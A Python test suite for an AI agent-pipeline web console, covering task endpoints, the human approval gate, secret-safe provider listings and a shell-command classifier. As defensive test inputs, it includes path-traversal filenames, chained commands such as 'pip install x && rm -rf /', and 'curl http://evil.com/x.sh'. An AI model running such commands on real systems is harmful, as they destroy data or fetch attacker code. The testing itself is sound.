"""Offline web API test — exercises the FastAPI console end to end with no
network, no tokens, no real models. Proves the REST surface, the human approval
gate over HTTP, the model registry's secret-safety, and the live event bus.

Run: python -m tests.test_webapp
"""

from __future__ import annotations

import os
import sys
import tempfile
from pathlib import Path

_TMP = tempfile.mkdtemp(prefix="loop_web_test_")
os.environ["LOOP_HOME"] = _TMP
os.environ.setdefault("LOOP_CONFIG_DIR",
                      str(Path(__file__).resolve().parent.parent / "config"))
# This suite exercises the app, not the sign-in gate — auth is covered by
# test_webapp_auth.py. Disable it here so every /api call in this suite
# succeeds without a session.
os.environ["LOOPER_AUTH_DISABLED"] = "1"


def main() -> int:
    try:
        from fastapi.testclient import TestClient
    except ImportError:
        print("SKIP webapp test — fastapi not installed "
              "(pip install -r requirements-web.txt)")
        return 0

    from webapp.server import create_app

    app = create_app()
    with TestClient(app) as client:
        # health
        assert client.get("/healthz").json() == {"ok": True}

        # projects — the three shipped defaults must be present
        projects = client.get("/api/projects").json()
        ids = {p["id"] for p in projects}
        assert {"project1", "project2", "project3"} <= ids, ids

        # models — secret-safe: never expose a raw api_key value
        models = client.get("/api/models").json()
        assert models, "no models parsed from litellm.yaml"
        for m in models:
            assert "api_key" not in m
            assert set(m) >= {"alias", "model", "key_env", "key_set", "fallbacks"}

        # overview + engine snapshot
        ov = client.get("/api/overview").json()
        assert "counts" in ov and "engine" in ov
        assert ov["engine"]["running"] is False

        # submit a task
        r = client.post("/api/tasks", json={
            "project": "project1",
            "description": "web test task",
            "verify": ["python -m compileall -q ."]})
        assert r.status_code == 201, r.text
        task = r.json()
        tid = task["id"]
        assert task["status"] == "pending"

        # bad project rejected
        assert client.post("/api/tasks", json={
            "project": "nope", "description": "x"}).status_code == 404
        # empty description rejected (pydantic min_length)
        assert client.post("/api/tasks", json={
            "project": "project1", "description": ""}).status_code == 422

        # fetch it back + filter
        got = client.get(f"/api/tasks/{tid}").json()
        assert got["id"] == tid
        listed = client.get("/api/tasks?project=project1").json()
        assert any(t["id"] == tid for t in listed)

        # approval gate guard: a pending task cannot be approved
        assert client.post(f"/api/tasks/{tid}/approve").status_code == 409

        # simulate the pipeline reaching the human gate, then approve over HTTP
        from loopeng.config import load
        from loopeng.state import Store
        store = Store(load().paths.db)
        store.init()
        t = store.get(tid)
        t.status = "awaiting_approval"
        store.update(t)

        appr = client.post(f"/api/tasks/{tid}/approve")
        assert appr.status_code == 200, appr.text
        assert appr.json()["status"] == "approved"

        # reject flow on a fresh task
        r2 = client.post("/api/tasks", json={
            "project": "project2", "description": "to reject"}).json()
        t2 = store.get(r2["id"]); t2.status = "awaiting_approval"; store.update(t2)
        rej = client.post(f"/api/tasks/{r2['id']}/reject",
                          json={"reason": "not needed"})
        assert rej.status_code == 200 and rej.json()["status"] == "blocked"

        # memory + traces endpoints respond
        assert "memory" in client.get("/api/memory/project1").json()
        assert isinstance(client.get("/api/traces").json(), list)

        # unknown project rejected on BOTH memory endpoints (found during
        # audit: the read side had no such check, letting a project id like
        # "..\\some_file" resolve outside the memory dir on Windows, where
        # pathlib treats backslash as a separator — arbitrary file read)
        assert client.get("/api/memory/no-such-project").status_code == 404
        assert client.put("/api/memory/no-such-project",
                          json={"content": "x"}).status_code == 404

        # ---- NEW: dashboard grouping + drilldown ids ----------------------
        ov2 = client.get("/api/overview").json()
        assert "grouped" in ov2 and "group_ids" in ov2
        assert set(ov2["grouped"]) >= {"total", "published", "waiting",
                                       "in_flight", "failed"}
        # time-range filter accepted
        assert client.get("/api/overview?since=0&until=99999999999").status_code == 200

        # ---- NEW: task delete + rerun -------------------------------------
        r3 = client.post("/api/tasks", json={
            "project": "project1", "description": "to delete"}).json()
        assert client.delete(f"/api/tasks/{r3['id']}").status_code == 200
        assert client.get(f"/api/tasks/{r3['id']}").status_code == 404
        # rerun a terminal task
        r4 = client.post("/api/tasks", json={
            "project": "project1", "description": "to rerun"}).json()
        t4 = store.get(r4["id"]); t4.status = "failed"; store.update(t4)
        rr = client.post(f"/api/tasks/{r4['id']}/rerun")
        assert rr.status_code == 201 and rr.json()["status"] == "pending"
        # can't rerun a non-terminal task
        assert client.post(f"/api/tasks/{r4['id']}/rerun").status_code == 409

        # ---- NEW: bulk clear-finished --------------------------------------
        done1 = client.post("/api/tasks", json={
            "project": "project2", "description": "finished one"}).json()
        t_done1 = store.get(done1["id"]); t_done1.status = "published"; store.update(t_done1)
        inflight = client.post("/api/tasks", json={
            "project": "project2", "description": "still running"}).json()
        t_inflight = store.get(inflight["id"]); t_inflight.status = "working"; store.update(t_inflight)
        cleared = client.delete("/api/tasks?project=project2")
        assert cleared.status_code == 200, cleared.text
        body = cleared.json()
        assert done1["id"] in body["deleted"]
        assert inflight["id"] not in body["deleted"]
        assert body["skipped_in_flight"] >= 1
        # the in-flight task survives; the finished one is gone
        assert client.get(f"/api/tasks/{inflight['id']}").status_code == 200
        assert client.get(f"/api/tasks/{done1['id']}").status_code == 404

        # ---- NEW: task chat (read-only Q&A, mocked gateway — no network) ---
        # Mocks OpenAICompatibleGateway itself (rather than a factory seam)
        # since that's what webapp.chat actually constructs — kept loose on
        # exact prompt wording since that's expected to keep evolving; the
        # one thing asserted is that the task's own id reaches the model,
        # proving the real task context is wired through, not a stub.
        from webapp import chat as task_chat

        chat_task = r4["id"]

        class MockChatGateway:
            async def complete(self, model, system, user, max_tokens=4096, temperature=0.2):
                assert chat_task in system or chat_task in user
                return "It failed because X. Try Y before rerunning."

            async def aclose(self):
                pass

        task_chat.OpenAICompatibleGateway = lambda cfg: MockChatGateway()

        empty_hist = client.get(f"/api/tasks/{chat_task}/chat")
        assert empty_hist.status_code == 200 and empty_hist.json() == []

        asked = client.post(f"/api/tasks/{chat_task}/chat",
                            json={"message": "Why did this fail?"})
        assert asked.status_code == 200, asked.text
        assert "Try Y" in asked.json()["reply"]

        hist = client.get(f"/api/tasks/{chat_task}/chat").json()
        assert len(hist) == 2
        assert hist[0]["role"] == "user" and hist[0]["content"] == "Why did this fail?"
        assert hist[1]["role"] == "assistant" and "Try Y" in hist[1]["content"]

        # unknown task -> 404 on both chat endpoints
        assert client.get("/api/tasks/no-such-task/chat").status_code == 404
        assert client.post("/api/tasks/no-such-task/chat",
                           json={"message": "hi"}).status_code == 404
        # empty message rejected before it ever reaches the model
        assert client.post(f"/api/tasks/{chat_task}/chat",
                           json={"message": ""}).status_code == 422

        # ---- NEW: memory write --------------------------------------------
        wm = client.put("/api/memory/project1",
                        json={"content": "custom memory note"})
        assert wm.status_code == 200
        assert "custom memory note" in client.get(
            "/api/memory/project1").json()["memory"]

        # ---- NEW: project CRUD (rename, approval mode, models, add/del) ---
        created = client.post("/api/projects", json={
            "id": "webtestproj", "name": "Web Test Project",
            "leader": "qwen-coder-local", "worker": "qwen-coder-local",
            "approval_mode": "auto", "verify": ["python -m compileall -q ."]})
        assert created.status_code == 201, created.text
        assert created.json()["approval_mode"] == "auto"
        # duplicate id rejected
        assert client.post("/api/projects", json={
            "id": "webtestproj", "name": "dup", "leader": "qwen-coder-local",
            "worker": "qwen-coder-local"}).status_code == 400
        # rename + change approval method + swap model
        patched = client.patch("/api/projects/webtestproj", json={
            "name": "Renamed Project", "approval_mode": "plan",
            "leader": "qwen-coder-local"})
        assert patched.status_code == 200, patched.text
        assert patched.json()["name"] == "Renamed Project"
        assert patched.json()["approval_mode"] == "plan"
        # invalid model alias rejected
        assert client.patch("/api/projects/webtestproj", json={
            "leader": "no-such-model"}).status_code == 400
        # invalid approval mode rejected
        assert client.patch("/api/projects/webtestproj", json={
            "approval_mode": "nonsense"}).status_code == 400
        # delete it
        assert client.delete("/api/projects/webtestproj").status_code == 200
        assert not any(p["id"] == "webtestproj"
                       for p in client.get("/api/projects").json())

        # ---- NEW: provider registry (secret-safe, offline) -----------------
        provs = client.get("/api/providers").json()
        assert provs and isinstance(provs, list)
        for p in provs:
            assert set(p) >= {"id", "label", "requires_key", "key_present",
                              "local", "example_models"}
            # never leak a key value — only the boolean presence flag
            assert "api_key" not in p and "env_value" not in p
            assert isinstance(p["key_present"], bool)

        # ---- NEW: assistant chat / history / upload (mocked gateway) -------
        # Same seam as the task-chat mock above: patch the gateway class that
        # webapp.chat constructs, so nothing touches the network in CI.
        captured: dict = {}

        class MockAssistantGateway:
            async def complete(self, model, system, user,
                               max_tokens=4096, temperature=0.2):
                captured["model"] = model
                captured["user"] = user
                return "assistant reply: hello back"

            async def aclose(self):
                pass

        task_chat.OpenAICompatibleGateway = lambda cfg: MockAssistantGateway()

        # history starts clean
        assert client.delete("/api/assistant/history").json()["cleared"] is True
        assert client.get("/api/assistant/history").json() == []

        ac = client.post("/api/assistant/chat", json={"message": "hello there"})
        assert ac.status_code == 200, ac.text
        assert "hello back" in ac.json()["reply"]
        # the default model is the assistant leader alias (no dead branch)
        from loopeng.providers import ASSISTANT_LEADER_ALIAS
        assert ac.json()["model"] == ASSISTANT_LEADER_ALIAS
        assert "hello there" in captured["user"]

        ah = client.get("/api/assistant/history").json()
        assert len(ah) >= 2
        assert ah[0]["role"] == "user" and ah[0]["content"] == "hello there"
        assert ah[-1]["role"] == "assistant"

        # explicit model override is honoured end to end
        ac2 = client.post("/api/assistant/chat",
                          json={"message": "again", "model": "qwen-coder-local"})
        assert ac2.status_code == 200
        assert ac2.json()["model"] == "qwen-coder-local"
        assert captured["model"] == "qwen-coder-local"

        # empty message rejected before reaching the model
        assert client.post("/api/assistant/chat",
                           json={"message": ""}).status_code == 422

        # DELETE clears it again
        assert client.delete("/api/assistant/history").json()["cleared"] is True
        assert client.get("/api/assistant/history").json() == []

        # upload: ingested into the memory backbone (local markdown backend)
        up = client.post("/api/assistant/upload",
                         files={"file": ("notes.txt",
                                         b"network engineering reference note",
                                         "text/plain")})
        assert up.status_code == 200, up.text
        assert up.json()["filename"] == "notes.txt"
        assert up.json()["chars"] > 0
        assert "backend" in up.json()
        # empty upload rejected
        assert client.post("/api/assistant/upload",
                           files={"file": ("empty.txt", b"", "text/plain")}
                           ).status_code == 400

        # ---- NEW: task attachments (GET + POST) ----------------------------
        att_task = client.post("/api/tasks", json={
            "project": "project1", "description": "task with attachments"}).json()
        atid = att_task["id"]
        assert client.get(f"/api/tasks/{atid}/attachments").json()["files"] == []

        posted = client.post(f"/api/tasks/{atid}/attachments",
                             files={"file": ("spec.txt", b"build it like this",
                                             "text/plain")})
        assert posted.status_code == 200, posted.text
        assert posted.json()["filename"] == "spec.txt"
        assert posted.json()["bytes"] == len(b"build it like this")

        files = client.get(f"/api/tasks/{atid}/attachments").json()["files"]
        assert [f["filename"] for f in files] == ["spec.txt"]
        assert files[0]["bytes"] > 0

        # a path-traversal filename is sanitised, never written outside the dir
        trav = client.post(f"/api/tasks/{atid}/attachments",
                           files={"file": ("../../evil.txt", b"x", "text/plain")})
        assert trav.status_code == 200
        assert "/" not in trav.json()["filename"]
        assert "\\" not in trav.json()["filename"]
        assert ".." not in Path(trav.json()["filename"]).parts

        # the engine can read attachment text back as leader context
        from webapp import services as web_services
        assert "build it like this" in web_services.read_attachment_context(atid)

        # ---- NEW: task summary ---------------------------------------------
        # absent until the runner writes one
        assert client.get(f"/api/tasks/{atid}/summary").status_code == 404
        from loopeng.config import load as _load_cfg
        sdir = _load_cfg().paths.home / "assistant" / "task_summaries"
        sdir.mkdir(parents=True, exist_ok=True)
        (sdir / f"{atid}.md").write_text("# Session summary\nPLAN ok\n",
                                         encoding="utf-8")
        summ = client.get(f"/api/tasks/{atid}/summary")
        assert summ.status_code == 200, summ.text
        assert summ.json()["task_id"] == atid
        assert "PLAN ok" in summ.json()["markdown"]

        # ---- NEW: PATCH /api/tasks/{id} (edit brief + verify) --------------
        ed = client.patch(f"/api/tasks/{atid}",
                          json={"description": "revised brief",
                                "verify": ["python -m compileall -q ."]})
        assert ed.status_code == 200, ed.text
        assert ed.json()["description"] == "revised brief"
        assert client.get(f"/api/tasks/{atid}").json()["description"] == "revised brief"
        # unknown task -> 404
        assert client.patch("/api/tasks/no-such-task",
                            json={"description": "x"}).status_code == 404
        # blank description rejected
        assert client.patch(f"/api/tasks/{atid}",
                            json={"description": "   "}).status_code == 400
        # an in-flight task's brief is frozen
        t_busy = store.get(atid); t_busy.status = "working"; store.update(t_busy)
        assert client.patch(f"/api/tasks/{atid}",
                            json={"description": "mid-flight"}).status_code == 400
        t_busy.status = "pending"; store.update(t_busy)

        # ---- NEW: memory backend status + graph ----------------------------
        mb = client.get("/api/memory-backend")
        assert mb.status_code == 200, mb.text
        assert "backend" in mb.json()
        # secret-safety: no key material in the status payload
        assert not any("KEY" in k.upper() and isinstance(v, str)
                       for k, v in mb.json().items())

        g = client.get("/api/graph")
        assert g.status_code == 200, g.text
        gj = g.json()
        assert "nodes" in gj and "edges" in gj
        assert isinstance(gj["nodes"], list) and isinstance(gj["edges"], list)
        assert gj["nodes"], "platform graph returned no nodes"
        node_ids = {n.get("id") for n in gj["nodes"]}
        # every edge must reference real nodes (no dangling graph edges)
        for e in gj["edges"]:
            assert e.get("source") in node_ids, e
            assert e.get("target") in node_ids, e

        # live WebSocket: a trace event reaches a subscriber
        from loopeng.observability import trace
        with client.websocket_connect("/api/ws") as ws:
            trace("test.web.event", marker="ok")
            seen = False
            for _ in range(20):
                msg = ws.receive_json()
                if msg.get("event") == "test.web.event":
                    seen = True
                    break
            assert seen, "trace event did not reach the websocket"

        # ---- NEW: sequential task IDs (item 4) -------------------------------
        # Stored ids are URL-safe digits (no '#'); display_id is the pretty form.
        assert tid.isdigit() and int(tid) >= 10000000, tid
        assert tid != atid  # atid was created earlier, this one is sequential
        listed = client.get("/api/tasks").json()
        mine = [t for t in listed if t["id"] == tid][0]
        assert mine["display_id"] == "#" + tid, mine["display_id"]

        # ---- NEW: approval brief (item 1) --------------------------------------
        # drive a task to awaiting_approval and check the brief is complete
        t_appr = store.get(atid)
        t_appr.status = "awaiting_approval"
        t_appr.result = "all gates green"
        store.update(t_appr)
        brief = client.get(f"/api/tasks/{atid}/approval-brief")
        assert brief.status_code == 200, brief.text
        bj = brief.json()
        for key in ("what_you_are_approving", "description", "gates",
                    "issues", "outstanding", "file_count"):
            assert key in bj, key
        assert isinstance(bj["gates"], dict)

        # ---- NEW: rework requires comments + requeues (item 1) -----------------
        # rework with empty comments is refused
        r_empty = client.post(f"/api/tasks/{atid}/rework", json={"comments": "   "})
        assert r_empty.status_code == 409, r_empty.text
        # real rework requeues
        r_ok = client.post(f"/api/tasks/{atid}/rework",
                           json={"comments": "change the layout and use dark mode"})
        assert r_ok.status_code == 200, r_ok.text
        assert r_ok.json()["status"] == "pending"
        assert "dark mode" in store.get(atid).description

        # ---- NEW: needs_input is paused, not terminal; answer resumes (items 5/11)
        t_blk = store.get(atid)
        t_blk.status = "needs_input"
        t_blk.question = "Confirm the colour scheme before continuing."
        store.update(t_blk)
        tj = client.get(f"/api/tasks/{atid}").json()
        assert tj["needs_input"] is True
        assert tj["terminal"] is False
        assert tj["paused"] is True
        # answering the leader resumes the task
        ans = client.post(f"/api/tasks/{atid}/answer", json={"answer": "dark mode, blue accents"})
        assert ans.status_code == 200, ans.text
        assert ans.json()["status"] == "pending"
        assert store.get(atid).status == "pending"
        assert store.get(atid).question == ""

        # ---- NEW: live view (item 3) -------------------------------------------
        t_live = store.get(atid)
        t_live.status = "working"; t_live.stage = "working"; t_live.agent = "worker"
        t_live.description = "do the work"; t_live.activity = "writing code"
        store.update(t_live)
        lv = client.get(f"/api/tasks/{atid}/live")
        assert lv.status_code == 200, lv.text
        lj = lv.json()
        for key in ("flow", "mind_map", "commands", "thinking_log",
                    "current_agent", "leader_model", "worker_model"):
            assert key in lj, key
        assert len(lj["flow"]) == 11
        assert "nodes" in lj["mind_map"] and "edges" in lj["mind_map"]

        # ---- NEW: preview honest when nothing produced; serves when present ----
        pr = client.get(f"/api/tasks/{atid}/preview")
        assert pr.status_code == 200
        prj = pr.json()
        assert prj["previewable"] is False
        assert prj["reason"]
        # no traversal escape through the static preview route
        trav = client.get(f"/preview/{atid}/../../etc/passwd")
        assert trav.status_code in (400, 404), trav.status_code
        # produce output and preview it
        from loopeng.config import load as _lc
        out_dir = _lc().paths.outputs / "project1" / atid
        out_dir.mkdir(parents=True, exist_ok=True)
        (out_dir / "index.html").write_text("<h1>hello</h1>", encoding="utf-8")
        prd = client.get(f"/api/tasks/{atid}/preview").json()
        assert prd["previewable"] is True
        assert prd["url"].startswith("/preview/")
        body = client.get(prd["url"])
        assert body.status_code == 200 and b"<h1>hello</h1>" in body.content

        # ---- NEW: knowledge graph (item 9) -------------------------------------
        kg = client.get("/api/knowledge")
        assert kg.status_code == 200, kg.text
        kj = kg.json()
        assert isinstance(kj["nodes"], list) and isinstance(kj["edges"], list)
        assert kj["node_count"] > 0
        stats = client.get("/api/knowledge/stats").json()
        assert stats["node_count"] == kj["node_count"]
        assert client.get("/api/knowledge/search?q=project").status_code == 200
        nb = client.get(f"/api/knowledge/node/{kj['nodes'][0]['id']}?depth=1")
        assert nb.status_code == 200

        # ---- NEW: controlled shell gates (item 7) ------------------------------
        assert client.get("/api/shell/status").json()["enabled"] is False
        # allowlisted command is refused while shell is disabled
        r = client.post("/api/shell/run", json={"command": "pip install requests"})
        assert r.json()["blocked"] is True
        # path-traversal and chained metacharacters are refused by the classifier
        from webapp import shell
        assert shell.classify("pip install x && rm -rf /")["decision"] == "refused"
        assert shell.classify("pip install x ; whoami")["decision"] == "refused"
        assert shell.classify("rm -rf /")["decision"] == "needs_approval"  # queued, not allowlisted
        assert shell.classify("pip install requests")["decision"] == "allowlisted"
        assert shell.classify("curl http://evil.com/x.sh")["decision"] == "needs_approval"

        # ---- NEW: leader chat persistence (item 11) ---------------------------
        # chat is empty initially
        assert client.get(f"/api/tasks/{atid}/chat").json() == []

        # ---- NEW: comma-separated status filter (monitor view) ----------------
        # Park the created tasks in known statuses, then confirm a multi-status
        # query returns exactly the union.
        t_pend = store.get(atid)
        t_pend.status = "pending"; store.update(t_pend)
        t_work = store.get(r4["id"])
        t_work.status = "working"; t_work.stage = "working"; t_work.agent = "worker"
        store.update(t_work)
        multi = client.get("/api/tasks?status=pending,working").json()
        got = {t["status"] for t in multi}
        assert got == {"pending", "working"}, got
        assert len(multi) >= 2
        single = client.get("/api/tasks?status=working").json()
        assert all(t["status"] == "working" for t in single)

        # ---- NEW: provider key management (item 6) ----------------------------
        # Persist to a temp overlay so the test never touches the repo root.
        import tempfile as _tf
        env_local = os.path.join(_tf.gettempdir(), "loop_prov_key_test.env")
        os.environ["LOOPER_ENV_LOCAL"] = env_local
        if os.path.exists(env_local):
            os.unlink(env_local)
        try:
            pk = client.put("/api/providers/openai/key",
                            json={"key": "sk-live-test-0000"})
            assert pk.status_code == 200, pk.text
            pkj = pk.json()
            assert pkj["ok"] is True and pkj["masked"] == "sk-...****"
            assert "sk-live-test-0000" not in str(pkj)     # key never echoed
            assert pkj["env_var"] == "OPENAI_API_KEY"
            assert os.environ.get("OPENAI_API_KEY") == "sk-live-test-0000"  # live now
            written = open(env_local, encoding="utf-8").read()
            assert "OPENAI_API_KEY=sk-live-test-0000" in written
            # replacing the key rewrites the line in place
            client.put("/api/providers/openai/key", json={"key": "sk-replaced-1"})
            written2 = open(env_local, encoding="utf-8").read()
            assert written2.count("OPENAI_API_KEY=") == 1
            assert "sk-live-test-0000" not in written2
            # provider status flips to green
            st_after = client.get("/api/providers").json()
            oai = next(p for p in st_after if p["id"] == "openai")
            assert oai["key_present"] is True
        finally:
            os.environ.pop("LOOPER_ENV_LOCAL", None)
            if os.path.exists(env_local):
                os.unlink(env_local)
        # unknown provider -> 404; empty key -> 400
        assert client.put("/api/providers/ghost/key",
                          json={"key": "sk-x"}).status_code == 404
        assert client.put("/api/providers/openai/key",
                          json={"key": ""}).status_code == 422
        # local providers (no key slot) are refused, not written
        assert client.put("/api/providers/ollama/key",
                          json={"key": "sk-x"}).status_code == 400

        print("WEBAPP TEST OK — REST, approval gate, model secret-safety, "
              "live WebSocket feed, sequential IDs, approval brief, rework, "
              "needs_input/resume, live view, preview, knowledge graph, "
              "controlled shell, leader chat, multi-status filter, and "
              "provider key management all verified.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
